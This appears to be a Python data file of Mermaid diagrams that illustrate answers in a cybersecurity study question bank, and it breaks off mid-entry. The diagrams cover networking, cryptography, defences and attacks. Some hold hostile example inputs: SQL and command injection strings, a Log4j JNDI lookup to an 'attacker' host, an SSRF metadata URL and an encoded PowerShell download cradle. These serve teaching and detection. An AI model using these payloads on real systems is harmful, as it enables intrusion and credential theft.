# Diagrams shown under the answers that are easier to understand as a picture.
# Keyed by question id (first 8 hex chars of sha1 of the English question). Mermaid syntax, English labels.
D = {}

# ---------- Networking ----------
D['e4e8ef29'] = '''flowchart TB
    L7["7 Application<br/>HTTP, DNS, SMTP<br/>SQL injection, phishing links"]
    L6["6 Presentation<br/>Encoding, compression, TLS formats"]
    L5["5 Session<br/>Opening and keeping sessions"]
    L4["4 Transport<br/>TCP, UDP, ports<br/>SYN flood, port scans"]
    L3["3 Network<br/>IP addresses, routers<br/>IP spoofing"]
    L2["2 Data Link<br/>MAC addresses, switches<br/>ARP spoofing, MAC flooding"]
    L1["1 Physical<br/>Cables, signals, Wi-Fi radio<br/>Wiretapping, jamming"]
    L7 --> L6 --> L5 --> L4 --> L3 --> L2 --> L1'''
D['e006f30b'] = '''flowchart LR
    subgraph OSI["OSI model"]
        direction TB
        O7["Application"] --- O6["Presentation"] --- O5["Session"] --- O4["Transport"] --- O3["Network"] --- O2["Data Link"] --- O1["Physical"]
    end
    subgraph TCPIP["TCP/IP model"]
        direction TB
        T4["Application"] --- T3["Transport"] --- T2["Internet"] --- T1["Network Access"]
    end
    O7 -.-> T4
    O6 -.-> T4
    O5 -.-> T4
    O4 -.-> T3
    O3 -.-> T2
    O2 -.-> T1
    O1 -.-> T1'''
D['73373ddb'] = '''sequenceDiagram
    participant C as Client
    participant S as Server
    Note over C,S: TCP: connection first, then reliable ordered data
    C->>S: SYN
    S->>C: SYN-ACK
    C->>S: ACK
    C->>S: Data
    S->>C: ACK for the bytes received
    Note over C,S: UDP: no handshake, no ACKs, no retransmission
    C->>S: Datagram
    C->>S: Datagram'''
D['d407c7e0'] = '''sequenceDiagram
    participant C as Client
    participant S as Server
    C->>S: SYN, seq = x
    S->>C: SYN-ACK, seq = y, ack = x+1
    C->>S: ACK, ack = y+1
    Note over C,S: Connection established, data flows
    C->>S: FIN-ACK
    S->>C: ACK
    S->>C: FIN-ACK
    C->>S: ACK'''
D['c315ba29'] = '''flowchart LR
    PC["PC<br/>IP 10.0.0.5<br/>MAC AA"] -->|"src MAC AA to dst MAC R1<br/>src IP 10.0.0.5 to dst IP 8.8.8.8"| R1["Router 1"]
    R1 -->|"src MAC R1 to dst MAC R2<br/>IP addresses unchanged"| R2["Router 2"]
    R2 -->|"src MAC R2 to dst MAC SRV<br/>IP addresses unchanged"| SRV["Server<br/>IP 8.8.8.8"]'''
D['cac011d5'] = '''sequenceDiagram
    participant V as Victim 192.168.1.10
    participant A as Attacker MAC EE
    participant G as Gateway 192.168.1.1
    V->>G: Who has 192.168.1.1? (broadcast)
    G->>V: 192.168.1.1 is at MAC 11
    Note over A: ARP has no authentication
    A->>V: Unsolicited reply: 192.168.1.1 is at MAC EE
    Note over V: Cache poisoned: gateway = MAC EE
    V->>A: Traffic meant for the gateway
    A->>G: Forwarded, so the victim notices nothing'''
D['a58551ed'] = '''flowchart TD
    A["Alert with source and destination IP"] --> B{"Inside 10.0.0.0/8,<br/>172.16.0.0/12 or 192.168.0.0/16?"}
    B -->|"Internal to external"| C["Possible C2 or exfiltration"]
    B -->|"External to internal"| D["Exposed service under attack"]
    B -->|"Internal to internal"| E["Possible lateral movement"]'''
D['b5d09a61'] = '''flowchart LR
    N["192.168.1.0/24"] --> S0["Block .0 to .63"]
    N --> S1["Block .64 to .127<br/>Network .64<br/>Hosts .65 to .126<br/>Broadcast .127<br/>Our host .100"]
    N --> S2["Block .128 to .191"]
    N --> S3["Block .192 to .255"]'''
D['7885fae1'] = '''flowchart LR
    subgraph HUB["Hub, Layer 1"]
        H["Hub"] --> HA["Port 1"]
        H --> HB["Port 2"]
        H --> HC["Port 3"]
    end
    subgraph SW["Switch, Layer 2"]
        S["Switch<br/>CAM table: MAC to port"] --> SB["Port 2 only"]
    end
    subgraph RT["Router, Layer 3"]
        R["Router<br/>Routing table: network to next hop"] --> RN["Another network"]
    end'''
D['c7e093f7'] = '''flowchart LR
    A["Data<br/>Application"] --> B["TCP header + data<br/>Segment"]
    B --> C["IP header + segment<br/>Packet"]
    C --> D["Ethernet header + packet + trailer<br/>Frame"]
    D --> E["Bits on the wire"]'''
D['0208fe8f'] = '''sequenceDiagram
    participant H as Host
    participant R1 as Router 1
    participant R2 as Router 2
    participant T as Target
    H->>R1: Probe, TTL 1
    R1->>H: ICMP Time Exceeded (hop 1 found)
    H->>R2: Probe, TTL 2
    R2->>H: ICMP Time Exceeded (hop 2 found)
    H->>T: Probe, TTL 3
    T->>H: Reply (destination reached)'''
D['b4740a48'] = '''flowchart LR
    A["10.0.0.5:51000"] --> N["NAT / firewall<br/>Translation log:<br/>10.0.0.5:51000 to 203.0.113.7:40001<br/>10.0.0.9:51000 to 203.0.113.7:40002"]
    B["10.0.0.9:51000"] --> N
    N --> I["Internet sees only<br/>203.0.113.7"]'''
D['bd029c0d'] = '''flowchart LR
    S1["Sender"] -->|"Unicast"| U["One host"]
    S2["Sender"] -->|"Broadcast"| B1["Every host on the segment"]
    S3["Sender"] -->|"Multicast"| G["Hosts that joined the group"]'''
D['7d0f752d'] = '''flowchart LR
    A["Packet leaves<br/>TTL 64"] --> R1["Router 1<br/>TTL 63"] --> R2["Router 2<br/>TTL 62"] --> R3["Router ...<br/>TTL keeps dropping"] --> Z["TTL 0<br/>Packet dropped,<br/>ICMP Time Exceeded sent back"]'''

# ---------- Protocols ----------
D['0764e9cf'] = '''sequenceDiagram
    participant B as Browser
    participant R as DNS resolver
    participant DNS as Root, TLD, authoritative
    participant W as Web server
    B->>R: Recursive query: example.com?
    R->>DNS: Iterative queries: root and TLD return referrals
    DNS->>R: Authoritative server returns the A record
    R->>B: IP address (cached for the TTL)
    B->>W: TCP handshake on 443
    B->>W: TLS handshake, certificate checked
    B->>W: HTTP GET / with cookies
    W->>B: HTTP 200 + HTML
    Note over B: Renders the page, fetches more resources'''
D['2af52a4a'] = '''sequenceDiagram
    participant C as Client (UDP 68)
    participant S as DHCP server (UDP 67)
    C->>S: Discover (broadcast)
    S->>C: Offer: IP, mask, gateway, DNS, lease
    C->>S: Request (broadcast)
    S->>C: Acknowledgment'''
D['c3b9e2dc'] = '''flowchart LR
    subgraph H["HTTP, port 80"]
        A["Browser"] -->|"password=Summer2026 in clear text"| B["Server"]
        X["Anyone on the path"] -.->|"can read it"| A
    end
    subgraph S["HTTPS, port 443"]
        C["Browser"] -->|"TLS-encrypted"| D["Server"]
        Y["Anyone on the path"] -.->|"sees IPs, ports, SNI, not the content"| C
    end'''
D['8e44cb5e'] = '''flowchart LR
    S["HTTP response"] --> A["2xx Success<br/>200 OK"]
    S --> B["3xx Redirect<br/>301 Moved Permanently"]
    S --> C["4xx Client error<br/>401 Unauthorized<br/>403 Forbidden<br/>404 Not Found"]
    S --> D["5xx Server error<br/>500 Internal Server Error"]'''
D['db0da680'] = '''flowchart TB
    subgraph G["GET"]
        G1["GET /search?q=report&id=7 HTTP/1.1"] --> G2["Parameters in the URL<br/>Appear in access logs and history"]
    end
    subgraph P["POST"]
        P1["POST /login HTTP/1.1<br/>body: user=sara&pass=..."] --> P2["Parameters in the body<br/>Usually not in access logs"]
    end'''
D['37723068'] = '''flowchart LR
    A["Sender's client"] -->|"SMTP 587"| B["Sender's mail server"]
    B -->|"MX lookup in DNS"| DNS["DNS"]
    B -->|"SMTP 25"| C["Recipient's mail gateway<br/>filtering"]
    C --> D["Recipient's mail server"]
    D -->|"IMAP 993 / POP3 995 / webmail"| E["Recipient"]'''
D['60a116f9'] = '''flowchart TD
    M["Incoming email<br/>From: service@bank.com"] --> SPF{"SPF: sending IP allowed<br/>and domain aligned with bank.com?"}
    SPF -->|"Yes"| P["DMARC pass"]
    SPF -->|"No"| DK{"DKIM: valid signature<br/>and d= aligned with bank.com?"}
    DK -->|"Yes"| P
    DK -->|"No"| F["DMARC fail: apply bank.com policy<br/>none, quarantine or reject"]'''
D['4357b779'] = '''flowchart LR
    A["From: service@paypal.com<br/>shown to the user"] --> X{"Matches a domain<br/>that passed?"}
    B["spf=pass for mailer-xyz.ru"] --> X
    C["dkim=pass for mailer-xyz.ru"] --> X
    X -->|"No"| F["dmarc=fail: spoofed"]'''
D['1db35fea'] = '''flowchart LR
    A["Compromised workstation"] -->|"SMB 445: copy tool to ADMIN$"| B["Server"]
    A -->|"Create and start a remote service"| B
    B -->|"Event 7045 service installed<br/>Event 4624 logon type 3"| L["Logs that reveal it"]'''

# ---------- Security fundamentals ----------
D['461747cf'] = '''flowchart TB
    CIA["CIA triad"] --> C["Confidentiality<br/>Only authorized readers<br/>Broken by: data breach, sniffing"]
    CIA --> I["Integrity<br/>No unauthorized changes<br/>Broken by: tampering, MITM edits"]
    CIA --> A["Availability<br/>Up when needed<br/>Broken by: DDoS, ransomware"]'''
D['b7eba2ae'] = '''flowchart LR
    T["Threat<br/>Ransomware group scanning the internet"] -->|"uses an exploit against"| V["Vulnerability<br/>Unpatched server"]
    V -->|"exists in"| A["Asset<br/>Customer database server"]
    A --> R["Risk = likelihood x impact"]'''
D['655d6e1b'] = '''flowchart LR
    A["Authentication<br/>Who are you?<br/>Password, MFA"] --> B["Authorization<br/>What may you do?<br/>Roles, ACLs"] --> C["Accounting<br/>What did you do?<br/>Logs"]'''
D['03a9b369'] = '''flowchart LR
    P["Phishing email"] --> L1["Email gateway"] --> L2["User awareness"] --> L3["EDR on the endpoint"] --> L4["Least privilege"] --> L5["Segmentation"] --> L6["Monitoring and SOC"]
    L1 -.->|"if it misses"| L2
    L3 -.->|"blocks or detects"| X["Attack stopped before it becomes a breach"]'''
D['22fc6a34'] = '''flowchart LR
    S["Security controls"] -->|"by function"| FN["Preventive: firewall, MFA<br/>Detective: IDS, SIEM<br/>Corrective: backups, IR<br/>Deterrent, compensating"]
    S -->|"by type"| TY["Administrative: policies, training<br/>Technical: encryption, access control<br/>Physical: locks, cameras"]'''
D['ed772c5b'] = '''flowchart LR
    A["Vulnerability found by attacker"] --> B["Exploited in the wild<br/>Zero-day: no patch exists"]
    B --> C["Vendor learns and releases a patch"]
    C --> D["Now a known vulnerability<br/>Risk remains until systems are patched"]'''
D['fb59c7e2'] = '''flowchart TB
    V["Virus<br/>Attaches to a file<br/>Spreads when the file runs"]
    W["Worm<br/>Spreads by itself over the network<br/>No user action needed"]
    T["Trojan<br/>Looks legitimate<br/>User runs it, payload installs"]'''
D['b3708402'] = '''flowchart LR
    subgraph AV["Antivirus"]
        A1["File"] --> A2{"Matches a known signature?"} -->|"Yes"| A3["Block"]
    end
    subgraph EDR["EDR"]
        E1["Process, command line,<br/>network, registry events"] --> E2["Behavior analytics"] --> E3["Alert + analyst response:<br/>isolate, kill, collect"]
    end'''
D['e1386e25'] = '''flowchart LR
    U["User + device"] --> PE{"Policy engine<br/>Identity, MFA,<br/>device health, context"}
    PE -->|"Allowed, least privilege"| APP["Only the requested app"]
    PE -->|"Denied"| X["Blocked"]
    APP --> M["Continuous monitoring<br/>assume breach"]'''
D['4aee13bf'] = '''flowchart LR
    K["Something you know<br/>Password, PIN"] --- H["Something you have<br/>Authenticator app, FIDO2 key"] --- A["Something you are<br/>Fingerprint, face"]'''
D['39b72a21'] = '''flowchart TB
    DAC["DAC<br/>Owner decides<br/>NTFS permissions"]
    MAC["MAC<br/>System enforces labels<br/>Military clearances"]
    RBAC["RBAC<br/>Permissions by role<br/>Finance role, HR role"]
    ABAC["ABAC<br/>Attributes decide<br/>department, device, time"]'''

# ---------- Cryptography ----------
D['e3a5cea0'] = '''flowchart TB
    subgraph EN["Encoding"]
        E1["hello"] <-->|"Base64, no key"| E2["aGVsbG8="]
    end
    subgraph HA["Hashing"]
        H1["hello"] -->|"SHA-256, one-way"| H2["2cf24dba..."]
    end
    subgraph EC["Encryption"]
        C1["hello"] -->|"AES + key"| C2["ciphertext"]
        C2 -->|"AES + same key"| C1
    end'''
D['906bd7e9'] = '''flowchart LR
    subgraph SYM["Symmetric"]
        direction TB
        S1["Plaintext"] -->|"Shared key"| S2["Ciphertext"] -->|"Same shared key"| S3["Plaintext"]
    end
    subgraph ASYM["Asymmetric"]
        direction TB
        A1["Plaintext"] -->|"Recipient's public key"| A2["Ciphertext"] -->|"Recipient's private key"| A3["Plaintext"]
    end'''
D['bedffe2f'] = '''flowchart LR
    P1["Password: Summer2026"] --> S1["+ salt 9f2a"] --> H1["Hash A"]
    P2["Password: Summer2026"] --> S2["+ salt c71e"] --> H2["Hash B, different"]
    H1 --> X["Same password, different hashes:<br/>rainbow tables useless"]
    H2 --> X'''
D['20734cfc'] = '''flowchart LR
    subgraph Sender
        M["Message"] --> H["Hash"] --> SG["Sign with<br/>sender's private key"]
    end
    SG --> SIG["Message + signature"]
    subgraph Receiver
        SIG --> V["Verify with<br/>sender's public key"]
        SIG --> H2["Hash the message"]
        V --> C{"Valid?"}
        H2 --> C
    end
    C -->|"Yes"| OK["Integrity, authenticity,<br/>non-repudiation"]'''
D['5ac806de'] = '''flowchart TB
    ROOT["Root CA<br/>in the browser trust store"] -->|"signs"| INT["Intermediate CA"]
    INT -->|"signs"| LEAF["Site certificate<br/>CN: www.example.com"]
    LEAF --> CHK["Browser checks:<br/>chain to a trusted root,<br/>name matches, not expired, not revoked"]'''
D['bbeab5ce'] = '''sequenceDiagram
    participant C as Client
    participant S as Server
    C->>S: ClientHello: cipher suites, key share
    S->>C: ServerHello: key share
    Note over C,S: Both derive handshake keys from (EC)DHE
    S->>C: Certificate, CertificateVerify, Finished (encrypted)
    Note over C: Verifies the chain and the server's signature
    C->>S: Finished
    Note over C,S: Encrypted application data after one round trip'''
D['20a905cc'] = '''flowchart LR
    A["Session 1<br/>ephemeral key, deleted"] --> R["Recorded by an attacker"]
    B["Session 2<br/>ephemeral key, deleted"] --> R
    L["Later: server private key stolen"] --> X{"Can recorded sessions<br/>be decrypted?"}
    R --> X
    X -->|"With forward secrecy"| NO["No"]'''
D['bc4d82e0'] = '''flowchart LR
    subgraph PH["Plain hash"]
        A1["Attacker edits message"] --> A2["Recomputes SHA-256"] --> A3["Receiver accepts it"]
    end
    subgraph HM["HMAC"]
        B1["Attacker edits message"] --> B2["Cannot compute HMAC<br/>without the secret key"] --> B3["Receiver rejects it"]
    end'''
D['cac49d43'] = '''flowchart LR
    E["Encryption"] --> C["Confidentiality"]
    H["Hash"] --> I["Integrity"]
    M["HMAC"] --> I
    M --> AU["Authentication"]
    DS["Digital signature"] --> I
    DS --> AU
    DS --> NR["Non-repudiation"]'''
D['a2437961'] = '''flowchart LR
    L["Laptop disk<br/>At rest: BitLocker"] -->|"In transit: TLS / VPN"| S["Server"]
    S --> DB["Database and backups<br/>At rest: storage encryption"]'''

# ---------- Network security ----------
D['da2f5114'] = '''flowchart LR
    subgraph SL["Stateless"]
        P1["Each packet"] --> R1{"Matches a rule?"}
    end
    subgraph SF["Stateful"]
        P2["Packet"] --> T{"Part of a connection<br/>in the state table?"}
        T -->|"Yes"| OK["Allow the reply"]
        T -->|"No, unsolicited ACK"| DROP["Drop"]
    end'''
D['223ee15b'] = '''flowchart TD
    P["Packet"] --> R1{"Rule 1: allow TCP 443 to web server"}
    R1 -->|"match"| A["Allow, stop checking"]
    R1 -->|"no match"| R2{"Rule 2: allow TCP 25 to mail server"}
    R2 -->|"match"| A
    R2 -->|"no match"| D["Implicit deny: drop"]'''
D['53a9248d'] = '''flowchart LR
    subgraph IDS["IDS, out of band"]
        I1["Internet"] --> I2["Switch"] --> I3["Servers"]
        I2 -.->|"SPAN copy"| I4["IDS: alerts only"]
    end
    subgraph IPS["IPS, inline"]
        P1["Internet"] --> P2["IPS: can drop"] --> P3["Servers"]
    end'''
D['4fdcdf88'] = '''flowchart LR
    T["Traffic"] --> S{"Signature-based:<br/>matches a known pattern?"}
    T --> A{"Anomaly-based:<br/>far from the baseline?"}
    S -->|"Yes"| AL["Alert"]
    A -->|"Yes"| AL'''
D['ca15246f'] = '''flowchart LR
    I["Internet"] --> FW1["Firewall"]
    FW1 -->|"Only needed ports: 443, 25, 53"| DMZ["DMZ<br/>Web, mail, DNS servers"]
    DMZ -->|"Tightly restricted"| FW2["Internal firewall"]
    FW2 --> LAN["Internal network"]'''
D['315ca788'] = '''flowchart TB
    FW["Internal firewall"] --- U["User VLAN"]
    FW --- S["Server VLAN"]
    FW --- F["Finance VLAN"]
    FW --- G["Guest VLAN"]
    U -.->|"Blocked unless a rule allows it"| F'''
D['74e7eb3c'] = '''flowchart LR
    subgraph S2S["Site-to-site"]
        B["Branch network"] <-->|"IPsec tunnel"| H["HQ network"]
    end
    subgraph RA["Remote access"]
        U["Laptop with VPN client"] <-->|"TLS or IPsec tunnel"| G["VPN gateway"] --> N["Corporate network"]
    end'''
D['3a14f443'] = '''flowchart LR
    subgraph FWD["Forward proxy"]
        C1["Users"] --> P1["Proxy: filter + log URLs"] --> I1["Internet"]
    end
    subgraph REV["Reverse proxy"]
        I2["Internet users"] --> P2["Reverse proxy / WAF:<br/>TLS, load balancing"] --> S2["Web servers"]
    end'''
D['2a322973'] = '''flowchart LR
    C["Client"] --> FW["Network firewall<br/>Layers 3-4: IP, port"] --> W["WAF<br/>Layer 7: HTTP request content"] --> APP["Web app"]
    W -.->|"blocks"| X["' OR 1=1, script tags, ../"]'''
D['e0ea5104'] = '''flowchart LR
    A["Attacker scanning inside"] --> H["Honeypot<br/>no business use"]
    U["Normal users"] -.->|"never touch it"| H
    H --> AL["Any touch = high-confidence alert"]'''
D['63dd5577'] = '''sequenceDiagram
    participant D as Device
    participant SW as Switch (802.1X)
    participant R as RADIUS / NAC
    D->>SW: Connects
    SW->>R: Who is this, is it compliant?
    alt Compliant, known user
        R->>SW: Allow, corporate VLAN
    else Unknown or non-compliant
        R->>SW: Quarantine or guest VLAN
    end'''
D['c39079e1'] = '''flowchart LR
    M["Malware on a host"] -->|"direct TCP 4444"| FW{"Egress firewall"}
    FW -->|"blocked + logged"| X["Alert"]
    M -->|"DNS to 8.8.8.8"| FW
    M -->|"web via proxy"| P["Proxy: allowed categories only"]'''
D['00c5f4e9'] = '''sequenceDiagram
    participant H as Infected host
    participant R as Internal DNS resolver
    participant SK as Sinkhole server
    H->>R: Where is bad-c2.example?
    Note over R: Domain is on the blocklist
    R->>H: Sinkhole IP
    H->>SK: Tries to reach C2
    Note over SK: Logs the host, C2 never reached'''
D['c1945090'] = '''flowchart LR
    A["MAC flooding"] --> A1["Port security"]
    B["DHCP starvation"] --> B1["DHCP snooping rate limit<br/>+ port security"]
    C["Rogue DHCP server"] --> C1["DHCP snooping<br/>trusted / untrusted ports"]
    D["ARP spoofing"] --> D1["Dynamic ARP Inspection"]
    E["VLAN hopping"] --> E1["Disable DTP, set access ports,<br/>no native VLAN for users"]'''
D['be0ab48c'] = '''flowchart LR
    FW["Firewall / proxy logs"] --> SIEM["SIEM<br/>NTP-synced, with asset context"]
    DNS["DNS logs"] --> SIEM
    FLOW["NetFlow / IPFIX"] --> SIEM
    IDS["IDS / NSM sensors"] --> SIEM
    EDR["EDR / Sysmon"] --> SIEM'''

# ---------- Attacks ----------
D['fbc637af'] = '''sequenceDiagram
    participant A as Attacker
    participant S as Server
    participant X as Spoofed addresses
    A->>S: SYN, source = spoofed IP
    S-->>X: SYN-ACK goes to the spoofed address, never answered
    A->>S: SYN, source = spoofed IP
    A->>S: SYN, source = spoofed IP
    Note over S: Half-open table fills up
    Note over S: Real users can't connect
    Note over S: Fix: SYN cookies, rate limits, DDoS scrubbing'''
D['031e662a'] = '''flowchart LR
    A["Attacker"] -->|"small queries,<br/>spoofed source = victim"| R["Open DNS / NTP reflectors"]
    R -->|"large responses"| V["Victim"]
    B["Botnet"] -->|"HTTP request flood"| V'''
D['323733b7'] = '''flowchart LR
    V["Victim"] <-->|"thinks it's the gateway"| A["Attacker in the middle"]
    A <-->|"thinks it's the victim"| G["Gateway"]
    A --> S["Signs: one MAC for several IPs,<br/>gateway MAC changed,<br/>floods of unsolicited ARP replies"]'''
D['948d7735'] = '''flowchart TB
    subgraph V["Vertical scan"]
        A1["One source"] --> B1["One host: ports 21, 22, 80, 443, 3389 ..."]
    end
    subgraph H["Horizontal scan"]
        A2["One source"] --> B2["Many hosts: same port 445"]
    end'''
D['b83ed65c'] = '''flowchart LR
    H["Infected host"] -->|"68656c6c6f.c2.evil.example<br/>6d7973656372.c2.evil.example"| R["DNS resolver"]
    R --> NS["Attacker's authoritative DNS"]
    NS -->|"TXT answers carry commands"| R
    S["Signs: long random subdomains,<br/>many unique names, high volume, TXT"] -.-> H'''
D['4bec5afe'] = '''sequenceDiagram
    participant A as Attacker
    participant S as Server
    participant V as Real owner of spoofed IP
    A->>S: SYN, source = spoofed IP
    S->>V: SYN-ACK goes to the real owner
    Note over A: Never sees the server's sequence number
    Note over A: So it can't complete the handshake'''
D['c1f5f629'] = '''flowchart LR
    A["Attacker"] -->|"compromises"| W["Industry website<br/>the targets trust"]
    T["Employees of target company"] -->|"visit as usual"| W
    W -->|"exploit or malicious download"| T'''
D['3343314a'] = '''sequenceDiagram
    participant H as Infected host
    participant C as C2 server
    loop About every 60 seconds, small jitter
        H->>C: HTTPS check-in, similar size
        C->>H: Sleep or task
    end
    Note over H,C: Regular timing and size give beaconing away'''
D['1a177d31'] = '''flowchart LR
    A["Sender<br/>display name vs real address,<br/>lookalike domain, Reply-To"] --> B["Headers<br/>SPF, DKIM, DMARC,<br/>Received path"]
    B --> C["Content<br/>urgency, credential or payment request,<br/>odd attachment, mismatched link"]
    C --> D["Indicators<br/>domain age, sandbox,<br/>other recipients"]'''
D['7b184a44'] = '''flowchart TB
    subgraph Stack["Stack frame"]
        B["Buffer, 16 bytes"] --- SV["Saved data"] --- RA["Return address"]
    end
    IN["Input longer than 16 bytes"] -->|"overwrites"| RA
    RA --> J["Execution jumps to attacker code"]
    M["Mitigations: stack canaries,<br/>DEP/NX, ASLR, bounds checking"] -.-> J'''

# ---------- Web ----------
D['a4ac30d6'] = '''flowchart TB
    subgraph BAD["Vulnerable: string concatenation"]
        B1["SELECT * FROM users WHERE name = ' + input + '"] --> B2["input: ' OR '1'='1"] --> B3["WHERE name = '' OR '1'='1'<br/>returns every row"]
    end
    subgraph GOOD["Fixed: parameterized query"]
        G1["SELECT * FROM users WHERE name = ?"] --> G2["input bound as data,<br/>never run as SQL"]
    end'''
D['511e9e38'] = '''sequenceDiagram
    participant A as Attacker
    participant W as Web app
    A->>W: id=5 AND 1=1
    W->>A: Normal page (true)
    A->>W: id=5 AND 1=2
    W->>A: Different page (false)
    A->>W: id=5 AND IF(condition, SLEEP(5), 0)
    W->>A: Response after 5 s means condition true'''
D['a335668a'] = '''sequenceDiagram
    participant A as Attacker
    participant S as Site
    participant V as Victim's browser
    A->>S: Posts comment with a script
    Note over S: Stored XSS saved in the database
    V->>S: Opens the page
    S->>V: Page + attacker's script
    V->>A: Script sends the session cookie'''
D['1386f387'] = '''flowchart TB
    subgraph X["XSS"]
        X1["Attacker script runs inside the site"] --> X2["Can read the page and act as the user"]
    end
    subgraph C["CSRF"]
        C1["Attacker page makes the browser<br/>send a request to the site"] --> C2["Cookies sent automatically,<br/>attacker can't read the response"]
    end'''
D['102f2ba2'] = '''flowchart LR
    S["Set-Cookie: session=abc"] --> SE["Secure<br/>HTTPS only"]
    S --> HO["HttpOnly<br/>hidden from JavaScript, limits XSS theft"]
    S --> SS["SameSite<br/>Strict / Lax / None, limits CSRF"]'''
D['c0d42332'] = '''flowchart LR
    U["User logs in with password + MFA"] --> T["Session cookie issued"]
    T -->|"stolen by XSS, infostealer,<br/>AiTM phishing proxy"| A["Attacker replays cookie"]
    A --> X["Logged in as the user,<br/>no password or MFA needed"]'''
D['4731b151'] = '''flowchart LR
    I["Form input: 127.0.0.1; cat /etc/passwd"] --> APP["App runs: ping -c 1 + input"]
    APP --> SH["Shell executes:<br/>ping -c 1 127.0.0.1<br/>cat /etc/passwd"]'''
D['05824a94'] = '''sequenceDiagram
    participant U as Customer 1001
    participant S as Server
    U->>S: GET /invoice?id=1001
    S->>U: Own invoice
    U->>S: GET /invoice?id=1002
    Note over S: Checks login only, not ownership
    S->>U: Another customer's invoice (IDOR)'''
D['86a8c1d1'] = '''flowchart LR
    A["Attacker"] -->|"url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"| W["Web app that fetches URLs"]
    W -->|"request from inside"| M["Cloud metadata service"]
    M -->|"temporary credentials"| W
    W -->|"returned to attacker"| A'''
D['39333cb5'] = '''flowchart LR
    L["Web access logs"] --> A["Many 404s: scanning"]
    L --> B["Many 401s: brute force"]
    L --> C["UNION, %27: SQL injection"]
    L --> D["script tags: XSS"]
    L --> E["../: path traversal"]
    L --> F["; | &&: command injection"]'''
D['4d497c3d'] = '''flowchart LR
    U["Untrusted input"] --> M["Mixed into code or a command"] --> I["Interpreter:<br/>SQL, shell, browser, LDAP"] --> X["Runs attacker data as instructions"]
    F["Fix: keep data and code separate"] -.-> M'''
D['5e5d738f'] = '''sequenceDiagram
    participant A as Attacker
    participant APP as Java app with Log4j 2
    participant L as Attacker LDAP server
    A->>APP: User-Agent: ${jndi:ldap://attacker/a}
    Note over APP: Log4j logs the string and resolves the lookup
    APP->>L: JNDI LDAP lookup
    L->>APP: Reference to remote Java class
    Note over APP: Remote code execution'''
D['68876595'] = '''flowchart LR
    B["Browser: JavaScript checks"] -->|"bypassed with Burp or curl"| S["Server: real validation"]
    S --> D{"Valid?"}
    D -->|"No"| R["Reject"]
    D -->|"Yes"| P["Process"]'''

# ---------- Windows / AD ----------
D['e3e057e7'] = '''flowchart LR
    L["Event 4624 / 4625<br/>Logon Type"] --> T2["2 Interactive: at the keyboard"]
    L --> T3["3 Network: share or resource"]
    L --> T10["10 RemoteInteractive: RDP"]
    L --> T5["4 Batch / 5 Service"]
    L --> T11["11 CachedInteractive"]'''
D['922e7e29'] = '''flowchart TD
    A["Many 4625 then 4624, same account"] --> B{"Source IP internal and usual?"}
    B -->|"Yes, user mistyped"| C["Likely benign, document"]
    B -->|"No, external or unusual"| D["Check Sub Status, logon type,<br/>activity after the logon"]
    D --> E["Escalate, reset or disable the account,<br/>check other accounts for spraying"]'''
D['0889d21b'] = '''flowchart LR
    subgraph BF["Brute force"]
        direction TB
        A1["One source"] -->|"many passwords"| B1["One account"]
    end
    subgraph SP["Password spraying"]
        direction TB
        A2["One source"] -->|"one common password"| B2["Many accounts"]
    end
    subgraph CS["Credential stuffing"]
        direction TB
        A3["Many IPs"] -->|"leaked username:password pairs"| B3["Many accounts"]
    end'''
D['2948a8cd'] = '''flowchart TB
    DC["Domain controller<br/>AD DS, Kerberos KDC,<br/>NTDS.dit with all hashes"]
    DC --- U["Users and groups"]
    DC --- C["Computers"]
    DC --- G["Group Policy"]'''
D['e6a2b6df'] = '''sequenceDiagram
    participant U as User
    participant KDC as KDC on the DC
    participant S as Service
    U->>KDC: AS-REQ (pre-auth)
    KDC->>U: AS-REP: TGT, encrypted with krbtgt key (4768)
    U->>KDC: TGS-REQ: TGT + SPN
    KDC->>U: TGS-REP: service ticket, encrypted with service account key (4769)
    U->>S: AP-REQ: service ticket
    S->>U: Access granted'''
D['36a02bf8'] = '''sequenceDiagram
    participant C as Client
    participant S as Server
    participant DC as Domain controller
    C->>S: NTLM negotiate
    S->>C: Challenge
    C->>S: Response computed from the NT hash
    S->>DC: Validate response (Event 4776)
    DC->>S: OK'''
D['a9e7bba0'] = '''flowchart LR
    A["Admin logs into infected PC"] --> B["Attacker dumps LSASS:<br/>NT hash"]
    B --> C["Authenticates to other hosts<br/>with the hash, no cracking"]
    C --> D["4624 type 3 NTLM from<br/>unusual sources, many hosts fast"]'''
D['c2dacc36'] = '''flowchart LR
    U["Any domain user"] -->|"TGS-REQ for SPN accounts"| KDC["KDC"]
    KDC -->|"Service tickets (4769),<br/>often RC4 0x17"| U
    U --> O["Crack offline"] --> P["Service account password"]'''
D['94add6e6'] = '''flowchart LR
    A["Domain admin rights:<br/>DCSync or NTDS.dit copy"] --> K["krbtgt hash stolen"]
    K --> F["Forge TGT for any user,<br/>any groups, long lifetime"]
    F --> D["Domain-wide access"]
    R["Recovery: reset krbtgt twice"] -.-> K'''
D['6362bd4c'] = '''flowchart TB
    SAM["SAM<br/>local account hashes"] --> A["Attacker targets"]
    NTDS["NTDS.dit on DCs<br/>every domain hash"] --> A
    LSASS["LSASS memory<br/>logged-on users: hashes, tickets"] --> A'''
D['fc28d3d8'] = '''flowchart LR
    GPO["GPO"] -->|"linked to"| OU["OU: Workstations"]
    OU --> P1["Password policy, audit policy,<br/>firewall, disable SMBv1"]
    ATT["Attacker with GPO edit rights"] -.->|"adds malicious scheduled task"| GPO'''
D['2bb7591b'] = '''flowchart LR
    A["Admin requests access"] --> AP["Approval + MFA"] --> V["Vault checks out<br/>a rotated password"] --> S["Recorded session,<br/>time-limited"]'''
D['1ed73b67'] = '''flowchart LR
    M["Malware"] --> RK["Run keys: Sysmon 13"]
    M --> SF["Startup folder"]
    M --> SV["New service: 7045"]
    M --> ST["Scheduled task: 4698"]
    M --> AC["New account: 4720"]
    M --> WMI["WMI subscription"]'''
D['a97baf32'] = '''flowchart LR
    W["winword.exe"] --> P["powershell.exe -nop -w hidden -enc SQBFAFgA..."]
    P --> D["Decode Base64 as UTF-16LE"] --> R["IEX (New-Object Net.WebClient).DownloadString(...)"]'''
D['30acebe2'] = '''flowchart TB
    subgraph OK["Normal"]
        E["explorer.exe"] --> WD["winword.exe"]
        SVC["services.exe"] --> SH["svchost.exe"]
    end
    subgraph BAD["Suspicious"]
        WD2["winword.exe"] --> PS["powershell.exe"]
        W3["w3wp.exe (IIS)"] --> CMD["cmd.exe"]
    end'''
D['16d1a991'] = '''flowchart LR
    S["Sysmon"] --> E1["1 Process create"]
    S --> E3["3 Network connection"]
